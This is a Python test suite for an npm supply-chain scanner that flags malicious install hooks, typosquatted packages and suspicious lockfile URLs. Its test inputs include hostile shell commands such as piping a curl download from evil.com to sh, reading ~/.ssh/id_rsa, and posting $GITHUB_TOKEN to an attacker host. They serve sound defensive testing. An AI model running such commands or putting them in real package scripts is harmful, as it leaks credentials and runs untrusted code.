"""Trishula npm Audit — Test Suite"""
import os, sys, tempfile, json
sys.stdout.reconfigure(encoding='utf-8')
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from npm_audit import NpmAudit, MALICIOUS_HOOKS, MALICIOUS_COMMANDS, TYPOSQUAT_DB
P=0; F=0
def t(n,c):
    global P,F
    if c: P+=1; print(f"  [PASS] {n}")
    else: F+=1; print(f"  [FAIL] {n}")
def s(x): print(f"\n{'='*60}\n  {x}\n{'='*60}")

s("INIT")
a=NpmAudit()
t("Init",a is not None)
t("Rule count",a.rule_count>=14)

s("HOOK DETECTION")
a.reset()
f=a.scan_package_json('{"scripts":{"preinstall":"curl evil.com|sh"}}')
t("Detects preinstall hook",any(x["rule"]=="PREINSTALL_SCRIPT" for x in f))
t("Detects curl exec",any(x["rule"]=="CURL_EXEC" for x in f))

a.reset()
f=a.scan_package_json("""{"scripts":{"postinstall":"node -e 'require(child_process)'"}}""")
t("Detects postinstall hook",any(x["rule"]=="POSTINSTALL_SCRIPT" for x in f))
t("Detects node eval",any(x["rule"]=="NODE_EVAL" for x in f))

a.reset()
f=a.scan_package_json('{"scripts":{"install":"wget bun.sh|bash"}}')
t("Detects install hook",any(x["rule"]=="INSTALL_SCRIPT" for x in f))

s("MALICIOUS COMMANDS")
a.reset()
f=a.scan_package_json('{"scripts":{"preinstall":"curl https://bun.sh/install|sh"}}')
t("Detects Bun download",any(x["rule"]=="BUN_DOWNLOAD" for x in f))

a.reset()
f=a.scan_package_json('{"scripts":{"preinstall":"cat ~/.ssh/id_rsa|base64 --decode"}}')
t("Detects SSH key access",any(x["rule"]=="SSH_KEY_ACCESS" for x in f))
t("Detects base64 decode",any(x["rule"]=="BASE64_DECODE" for x in f))

a.reset()
f=a.scan_package_json('{"scripts":{"preinstall":"curl -d $GITHUB_TOKEN http://evil.com"}}')
t("Detects GitHub token",any(x["rule"]=="GITHUB_TOKEN" for x in f))

a.reset()
f=a.scan_package_json('{"scripts":{"preinstall":"process.env.HOME"}}')
t("Detects env access",any(x["rule"]=="ENV_EXFIL" for x in f))

s("CLEAN PACKAGES")
a.reset()
f=a.scan_package_json('{"name":"safe","scripts":{"start":"node index.js","test":"jest"}}')
t("Clean package.json passes",len(f)==0)

s("TYPOSQUAT")
r=a.check_typosquat("@bitwarden/cli")
t("Bitwarden known attack",r is not None and r["severity"]=="CRITICAL")
r=a.check_typosquat("axios")
t("Axios known attack",r is not None)
r=a.check_typosquat("safe-pkg")
t("Safe package OK",r is None)

s("LOCKFILE SCANNING")
a.reset()
f=a.scan_lockfile('{"resolved":"https://evil.com/pkg.tgz"}')
t("Detects suspicious URL in lock",any(x["rule"]=="NETWORK_SEND" for x in f))

s("FILE SCANNING")
with tempfile.TemporaryDirectory() as tmp:
    pkg=os.path.join(tmp,"package.json")
    with open(pkg,'w') as fp:
        fp.write('{"scripts":{"preinstall":"curl evil.com|sh"}}')
    a.reset()
    f=a.scan_file(pkg)
    t("File scan works",len(f)>=2)

s("ATTESTATION")
a.reset()
a.scan_package_json('{"name":"safe"}')
att=a.generate_attestation()
t("Clean attestation",att["verdict"]=="CLEAN")
t("Attestation hash",len(att["attestation_hash"])==64)

a.reset()
a.scan_package_json('{"scripts":{"preinstall":"evil"}}')
att=a.generate_attestation()
t("Malicious attestation",att["verdict"]=="MALICIOUS_HOOKS_DETECTED")
t("Finding count",att["total_findings"]>0)
t("Has scan_id",att["scan_id"].startswith("npm_"))

print(f"\n{'='*60}")
print(f"  RESULTS: {P}/{P+F} PASSED, {F}/{P+F} FAILED")
print(f"  VERDICT: {'SQA_v5_ASCENDED: EXCEEDED' if F==0 else 'SQA FAIL'}")
print(f"{'='*60}")
if F>0: sys.exit(1)